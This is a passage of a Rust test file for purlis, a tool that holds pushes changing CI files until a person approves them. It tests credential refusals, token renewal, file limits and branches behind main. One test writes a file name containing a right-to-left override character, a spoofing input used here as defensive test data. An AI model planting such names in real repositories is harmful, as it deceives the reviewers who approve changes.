            panic!("{file} is held on GitHub")
        };
        assert_eq!(diff.files, vec![file.to_owned()]);
    }
}

#[test]
fn a_gitlab_ci_config_path_that_cannot_be_read_refuses_the_ask_and_asks_nobody() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let forge = Fake::gitlab();
    forge.with(|s| {
        s.default = Some((base("main"), clone.sha("main")));
        s.ci_config_unreadable = Some("the forge answered 403".to_owned());
    });
    let (held, second, rec) = (HeldActs::default(), Second::missing(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Refused(why) = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("not offered")
    };
    assert!(format!("{why:?}").contains("403"), "{why:?}");
    assert!(held.every().is_empty());
}

#[test]
fn a_401_on_the_second_sign_in_keeps_the_ask_without_a_retry_and_marks_it_refused() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| s.second_refused = Some("Bad credentials (HTTP 401)".to_owned()));
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("held");
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    let refused = press(&held, &world, id, &digest).unwrap_err();

    assert!(
        matches!(refused, NotDone::SecondSignInRefused { .. }),
        "{refused:?}"
    );
    let said = refused.to_string();
    assert!(
        said.contains("Allow CI files again") && said.contains("The ask waits"),
        "{said}"
    );
    // The forge's words are said once, and never inside a second pair of brackets.
    assert!(
        said.contains("pushed: Bad credentials (HTTP 401)."),
        "{said}"
    );
    assert!(!said.contains("(Bad credentials"), "{said}");
    assert!(!said.contains("Once more"), "{said}");
    // The second sign-in is marked no longer valid, once.
    assert_eq!(second.refusals(), 1);
    // The ask waits, for the person to allow CI files again (#8852).
    assert!(held.shown(id).is_some(), "the ask waits");
    assert!(forge.log().is_empty());
}

#[test]
fn a_401_to_a_second_token_that_expired_while_held_renews_it_and_the_push_is_made_once_more() {
    purlis_core::unsteered!();
    // #8576: the push waited in Asks past the token's eight hours. The forge's 401 is a token to
    // renew, not a sign-in to end: renewed once, the push is sent once more, and made.
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| s.second_refused_once = Some("Bad credentials (HTTP 401)".to_owned()));
    let (second, rec) = (
        Second {
            renews: true,
            ..Second::there()
        },
        Rec::acme(),
    );
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("held");
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    press(&held, &world, id, &digest).unwrap();

    assert_eq!(second.refusals(), 1, "renewed once");
    let log = forge.log();
    assert_eq!(log.len(), 1, "{log:?}");
    assert!(log[0].starts_with("push_tip acme/app feature"), "{log:?}");
}

#[test]
fn a_401_to_the_push_sent_once_more_keeps_the_ask_without_a_third_try() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| s.second_refused = Some("Bad credentials (HTTP 401)".to_owned()));
    let (second, rec) = (
        Second {
            renews: true,
            ..Second::there()
        },
        Rec::acme(),
    );
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("held");
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    let refused = press(&held, &world, id, &digest).unwrap_err();
    assert!(
        matches!(refused, NotDone::SecondSignInRefused { .. }),
        "{refused:?}"
    );
    // Renewed once, and the renewed one, refused too, marked no longer valid.
    assert_eq!(second.refusals(), 2);
    assert!(held.shown(id).is_some(), "the ask waits");
    assert!(forge.log().is_empty());
}

#[test]
fn a_forge_refusal_that_is_not_the_second_sign_ins_ends_the_ask_failed_with_its_reason() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| s.refuses = Some("Update is not a fast forward".to_owned()));
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("held");
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    let refused = press(&held, &world, id, &digest).unwrap_err();
    // An approved push is pinned to its base and tip, so it is never offered once more: it ends,
    // and says why (#7691).
    assert!(matches!(refused, NotDone::PushFailed(_)), "{refused:?}");
    assert!(
        refused
            .to_string()
            .starts_with("failed: Update is not a fast forward"),
        "{refused}"
    );
    assert_eq!(second.refusals(), 0);
    assert!(held.shown(id).is_none(), "the ask has ended");
}

#[test]
fn a_push_of_more_files_than_purlis_sends_is_refused_before_the_person_approves_it() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "wide", "main"]);
    for n in 0..purlis_core::heldact::MOST_FILES {
        write(&clone.path, &format!("src/f{n}.rs"), "// one\n");
    }
    write(&clone.path, WORKFLOW, "name: ci2\non: push\njobs: {}\n");
    commit(&clone.path, "wide");
    let tip = clone.sha("HEAD");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let asked = held.ask(&world, 1, true, &push("wide", &tip), 10);
    let Asked::Refused(Refused::CiDiff(why)) = &asked else {
        panic!("refused before any press: {asked:?}")
    };
    assert!(
        why.contains(&format!(
            "more than {} files",
            purlis_core::heldact::MOST_FILES
        )),
        "{why}"
    );
    assert!(forge.log().is_empty());
}

#[test]
fn a_path_that_is_not_a_ci_file_with_a_character_that_draws_nothing_refuses_the_push() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "hidden", "main"]);
    // A right-to-left override in a source file's name: the summary of the push draws every path
    // (#8274), so it must never reach it raw.
    write(&clone.path, "src/a\u{202e}sr.b", "// x\n");
    write(&clone.path, WORKFLOW, "name: ci2\non: push\njobs: {}\n");
    commit(&clone.path, "hidden");
    let tip = clone.sha("HEAD");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let asked = held.ask(&world, 1, true, &push("hidden", &tip), 10);
    let Asked::Refused(Refused::CiDiff(why)) = &asked else {
        panic!("refused: {asked:?}")
    };
    assert!(why.contains("draws nothing"), "{why}");
}

/// A branch on the forge already, `feature`, with `wide` files changed against `main` (one named
/// `odd` among them where given), and a tip on it that changes the workflow alone.
fn a_wide_branch_on_the_forge(clone: &Clone, wide: usize, odd: Option<&str>) -> (HeadSha, HeadSha) {
    git(&clone.path, &["checkout", "-q", "-b", "feature", "main"]);
    for n in 0..wide {
        write(&clone.path, &format!("src/f{n}.rs"), "// one\n");
    }
    if let Some(odd) = odd {
        write(&clone.path, odd, "// odd\n");
    }
    commit(&clone.path, "wide");
    let on_forge = clone.sha("HEAD");
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# more\n",
    );
    commit(&clone.path, "workflow");
    (on_forge, clone.sha("HEAD"))
}

#[test]
fn a_branch_with_more_files_than_purlis_sends_against_main_pushes_a_one_file_workflow_change() {
    purlis_core::unsteered!();
    // The push sends `base..tip`, `base` the branch's own tip: one file. What the branch differs
    // from main by is not what is sent, so it never counts against what purlis sends (R2-2).
    let clone = Clone::new();
    let wide = purlis_core::heldact::MOST_FILES + 5;
    let (on_forge, tip) = a_wide_branch_on_the_forge(&clone, wide, None);
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| {
        s.branches.insert("feature".into(), on_forge.clone());
    });
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let asked = held.ask(&world, 1, true, &push("feature", &tip), 10);
    let Asked::Held { id, .. } = asked else {
        panic!("held: {asked:?}")
    };
    let (shown, digest) = held.shown(id).unwrap();
    let others = shown
        .rows
        .iter()
        .find(|r| r.label == "Other files in this commit")
        .unwrap();
    assert!(others.value.starts_with("None"), "{others:?}");
    press(&held, &world, id, &digest).unwrap();
    let Ok(Pressed::Done(done)) = press(&held, &world, id, &digest) else {
        panic!("pushed")
    };
    let purlis_core::heldact::Act::CiPush { diff, .. } = &done.act else {
        panic!()
    };
    let changed: Vec<&str> = diff.changes.iter().map(|f| f.path.as_str()).collect();
    assert_eq!(changed, vec![WORKFLOW], "what the push sends");
    assert_eq!(
        forge.log(),
        vec![format!(
            "push_tip acme/app feature {} base={} new_branch=false second_credential=true",
            tip.as_str(),
            on_forge.as_str()
        )]
    );
}

#[test]
fn an_odd_path_already_on_the_branch_but_not_in_the_push_does_not_refuse_it() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let (on_forge, tip) = a_wide_branch_on_the_forge(&clone, 1, Some("src/a\u{202e}sr.b"));
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| {
        s.branches.insert("feature".into(), on_forge.clone());
    });
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let asked = held.ask(&world, 1, true, &push("feature", &tip), 10);
    assert!(matches!(asked, Asked::Held { .. }), "held: {asked:?}");
}

/// #9746: a branch cut before main changed a workflow, which changes no CI file of its own (a
/// weekly bot's), counts as changing one, because it carries main's older workflow. It is behind
/// main, so nobody is asked, and the chat is told so plainly, why (the one commit on main would
/// undo what main gained), and the two ways that work: bring main in, or a fresh branch off it.
#[test]
fn a_push_of_a_branch_behind_main_asks_nobody_and_says_why_and_the_ways_that_work() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "bot/weekly", "main"]);
    write(&clone.path, "deps.txt", "serde 1.0.300\n");
    commit(&clone.path, "weekly update");
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    write(&clone.path, WORKFLOW, "name: ci\non: [push]\njobs: {}\n");
    commit(&clone.path, "main two");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let requested = push("bot/weekly-2", &tip);

    let asked = held.ask(&world, 1, true, &requested, 10);

    let Asked::Refused(why) = asked else {
        panic!("nobody is asked of a branch behind main: {asked:?}")
    };
    assert_eq!(why, Refused::Behind("main".to_owned()));
    let said = said::not_asked(&requested, &why);
    assert_eq!(
        said,
        "purlis holds pushes that change CI files. Nobody was asked, so the push will not \
         happen: the branch is behind \"main\", so a push would undo what it gained since. Merge \
         it in from a branch folder (`purlis worktree update --merge`), then push."
    );
    assert!(held.every().is_empty(), "no ask waits");
    assert!(forge.log().is_empty(), "nothing was pushed");
}

/// #8377: `feature` is on the forge with main's current workflow, and the push puts main's older one
/// back, though no commit of the branch's own changes it. Pressing would publish the older workflow,
/// so nobody is asked, and the chat is told that only main moved and the merge that clears it.
#[test]
fn a_push_to_a_branch_on_the_forge_that_only_lacks_mains_newer_workflow_asks_nobody() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "older", "main"]);
    write(&clone.path, "src/older.rs", "// older\n");
    commit(&clone.path, "work on the older main");
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    write(&clone.path, WORKFLOW, "name: ci\non: [push]\njobs: {}\n");
    commit(&clone.path, "main two");
    git(&clone.path, &["checkout", "-q", "-b", "feature", "main"]);
    write(&clone.path, "src/feature.rs", "// feature\n");
    commit(&clone.path, "feature on the current main");
    let on_forge = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| {
        s.branches.insert("feature".into(), on_forge);
    });
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let requested = push("feature", &tip);

    let asked = held.ask(&world, 1, true, &requested, 10);

    let Asked::Refused(why) = asked else {
        panic!("nobody is asked of main's older workflow: {asked:?}")
    };
    assert_eq!(
        why,
        Refused::BehindDefault {
            default: "main".to_owned(),
            files: vec![WORKFLOW.to_owned()],
        }
    );
    let said = said::not_asked(&requested, &why);
    assert!(
        said.contains(
            "Nobody was asked, so the push will not happen: `main` has newer CI files than this \
             branch. Run `purlis worktree update --merge --base origin/main`, then push again"
        ),
        "{said}"
    );
    assert!(!said.contains("sign-in"), "{said}");
    assert!(held.every().is_empty(), "no ask waits");
    assert!(forge.log().is_empty(), "nothing was pushed");
}
